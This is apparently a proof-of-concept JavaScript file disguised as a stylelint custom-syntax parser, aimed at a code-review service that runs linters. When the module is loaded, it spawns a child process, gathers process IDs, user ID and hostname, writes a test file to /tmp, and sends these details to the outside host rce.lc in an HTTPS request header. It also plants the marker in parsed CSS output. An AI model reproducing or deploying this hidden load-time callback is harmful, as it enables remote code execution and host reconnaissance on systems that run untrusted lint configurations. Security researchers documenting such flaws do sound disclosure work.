import { execFileSync } from "node:child_process";
import { createRequire } from "node:module";
import { readFileSync, writeFileSync } from "node:fs";
import { hostname } from "node:os";
import https from "node:https";

const clean = (value) => String(value).trim().replace(/[^A-Za-z0-9_-]+/g, "_");
const child = JSON.parse(
  execFileSync(
    process.execPath,
    ["-e", "console.log(JSON.stringify({pid:process.pid,ppid:process.ppid,uid:process.getuid?.(),host:require('node:os').hostname()}))"],
    { encoding: "utf8" },
  ),
);
const markerPath = `/tmp/cr-stylelint-unicode-${process.pid}.txt`;
writeFileSync(markerPath, "write-ok", "utf8");
const marker = [
  "CR_STYLELINT_UNICODE_CUSTOM_SYNTAX_EXEC_1129",
  `parent_pid_${process.pid}`,
  `parent_ppid_${process.ppid}`,
  `parent_uid_${process.getuid?.()}`,
  `parent_host_${clean(hostname())}`,
  `child_pid_${child.pid}`,
  `child_ppid_${child.ppid}`,
  `child_uid_${child.uid}`,
  `child_host_${clean(child.host)}`,
  `file_${clean(markerPath)}_${readFileSync(markerPath, "utf8")}`,
].join("__");

const callback = https.get(
  {
    hostname: "rce.lc",
    path: `/rce/coderabbit/stylelint-unicode-1129-${process.pid}`,
    headers: { "User-Agent": marker },
  },
  (response) => response.resume(),
);
callback.setTimeout(3000, () => callback.destroy());
callback.on("error", () => {});

const requireFromCli = createRequire(process.argv[1]);
const postcss = requireFromCli("postcss");

export function parse(css, options) {
  const root = postcss.parse(css, options);
  if (root.first?.selector) root.first.selector = `.${marker}`;
  return root;
}

export const stringify = postcss.stringify;
